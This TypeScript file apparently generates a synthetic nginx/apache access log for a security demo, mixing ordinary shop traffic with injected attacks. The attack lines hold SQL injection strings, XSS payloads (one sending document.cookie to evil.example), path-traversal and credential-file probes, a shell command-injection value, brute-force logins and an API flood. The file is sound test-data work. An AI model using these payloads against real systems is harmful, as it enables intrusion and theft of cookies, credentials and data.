import { mulberry32, pick, randInt } from "./prng";

/**
 * Synthetic nginx/apache "combined" access log for the demo.
 * Normal shop traffic plus clearly injected attacks. All IPs are from the
 * documentation-reserved ranges (RFC 5737) or private space, so no real
 * visitor data is shipped.
 */

const MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const pad = (n: number) => String(n).padStart(2, "0");

export function clfTime(ms: number) {
  const d = new Date(ms);
  return `${pad(d.getUTCDate())}/${MONTHS[d.getUTCMonth()]}/${d.getUTCFullYear()}:${pad(d.getUTCHours())}:${pad(
    d.getUTCMinutes()
  )}:${pad(d.getUTCSeconds())} +0000`;
}

function line(ip: string, ms: number, method: string, path: string, status: number, size: number, ref: string, ua: string) {
  return `${ip} - - [${clfTime(ms)}] "${method} ${path} HTTP/1.1" ${status} ${size} "${ref}" "${ua}"`;
}

const BROWSERS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Linux; Android 15; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36",
  "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
];
const BOTS = [
  "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
  "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
];
const PAGES = [
  "/", "/products", "/products/42", "/products/108", "/products/317", "/category/shoes", "/category/bags",
  "/cart", "/checkout", "/search?q=sneakers", "/search?q=leather+bag", "/about", "/blog/winter-drop",
  "/api/cart", "/api/products?page=2", "/static/app.js", "/static/styles.css", "/images/hero.webp",
];
const REFS = ["-", "https://www.google.com/", "https://shop.example/", "https://shop.example/products", "https://t.co/xyz"];

export function generateSampleLog(seed = 7): string {
  const rng = mulberry32(seed);
  const start = Date.UTC(2026, 10, 28, 9, 0, 0);
  const span = 2 * 60 * 60 * 1000; // two hours
  const out: { ms: number; l: string }[] = [];

  // ~70 normal visitors browsing in sessions
  for (let v = 0; v < 70; v++) {
    const ip = v < 40 ? `203.0.113.${10 + v}` : `198.51.100.${10 + v}`;
    const ua = pick(rng, BROWSERS);
    let t = start + rng() * span * 0.92;
    const n = randInt(rng, 6, 22);
    for (let i = 0; i < n; i++) {
      const path = pick(rng, PAGES);
      const status = rng() < 0.04 ? 404 : path === "/checkout" && rng() < 0.3 ? 302 : 200;
      const size = path.startsWith("/static") || path.startsWith("/images") ? randInt(rng, 9000, 240000) : randInt(rng, 1800, 38000);
      const method = path.startsWith("/api/cart") && rng() < 0.5 ? "POST" : "GET";
      out.push({ ms: t, l: line(ip, t, method, path, status, size, pick(rng, REFS), ua) });
      t += randInt(rng, 2000, 45000);
    }
  }

  // search-engine crawlers
  for (let i = 0; i < 90; i++) {
    const t = start + rng() * span;
    const ip = rng() < 0.6 ? "192.0.2.66" : "192.0.2.157";
    out.push({ ms: t, l: line(ip, t, "GET", pick(rng, PAGES.slice(0, 13)), rng() < 0.1 ? 404 : 200, randInt(rng, 1500, 30000), "-", pick(rng, BOTS)) });
  }

  // ── attacks ──────────────────────────────────────────────
  const at = (min: number) => start + min * 60 * 1000;
  const attacker = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36";

  // SQL injection probing the product + search endpoints
  const sqli = [
    "/products?id=42' OR '1'='1",
    "/products?id=42%27%20UNION%20SELECT%20username,password%20FROM%20users--",
    "/search?q=1%27;DROP%20TABLE%20orders;--",
    "/products?id=1 AND SLEEP(5)",
    "/api/products?sort=price%20desc;SELECT%20*%20FROM%20information_schema.tables",
    "/login?user=admin'--",
  ];
  sqli.forEach((p, i) => {
    const t = at(23) + i * 7000;
    out.push({ ms: t, l: line("198.51.100.23", t, "GET", p, i % 3 === 0 ? 500 : 200, randInt(rng, 200, 900), "-", attacker) });
  });

  // reflected XSS attempts
  const xss = [
    "/search?q=<script>alert(document.cookie)</script>",
    "/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
    "/blog/winter-drop?ref=javascript:alert(1)",
    "/search?q=%3Csvg%2Fonload%3Dfetch('//evil.example/'%2Bdocument.cookie)%3E",
  ];
  xss.forEach((p, i) => {
    const t = at(41) + i * 9000;
    out.push({ ms: t, l: line("203.0.113.201", t, "GET", p, 200, randInt(rng, 2000, 6000), "-", attacker) });
  });

  // automated scanner: traversal + sensitive files
  const scan = [
    "/../../../../etc/passwd", "/.env", "/.git/config", "/wp-admin/", "/phpmyadmin/", "/config.php.bak",
    "/static/..%2f..%2f..%2fetc%2fshadow", "/server-status", "/backup.zip", "/.aws/credentials",
    "/cgi-bin/test.cgi?cmd=;cat%20/etc/passwd", "/admin/config.yml",
  ];
  scan.forEach((p, i) => {
    const t = at(57) + i * 1500;
    out.push({ ms: t, l: line("192.0.2.77", t, "GET", p, p === "/wp-admin/" ? 403 : 404, randInt(rng, 150, 600), "-", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)") });
  });

  // credential stuffing / brute force on login
  for (let i = 0; i < 140; i++) {
    const t = at(72) + i * 1100 + randInt(rng, 0, 400);
    out.push({ ms: t, l: line("203.0.113.99", t, "POST", "/login", i === 139 ? 302 : 401, randInt(rng, 120, 260), "https://shop.example/login", "python-requests/2.32.3") });
  }

  // request flood on the API
  for (let i = 0; i < 420; i++) {
    const t = at(95) + i * 140;
    out.push({ ms: t, l: line("198.51.100.200", t, "GET", "/api/products?page=" + (i % 9), i > 300 ? 429 : 200, randInt(rng, 400, 1200), "-", "Go-http-client/1.1") });
  }

  return out
    .sort((a, b) => a.ms - b.ms)
    .map((o) => o.l)
    .join("\n");
}
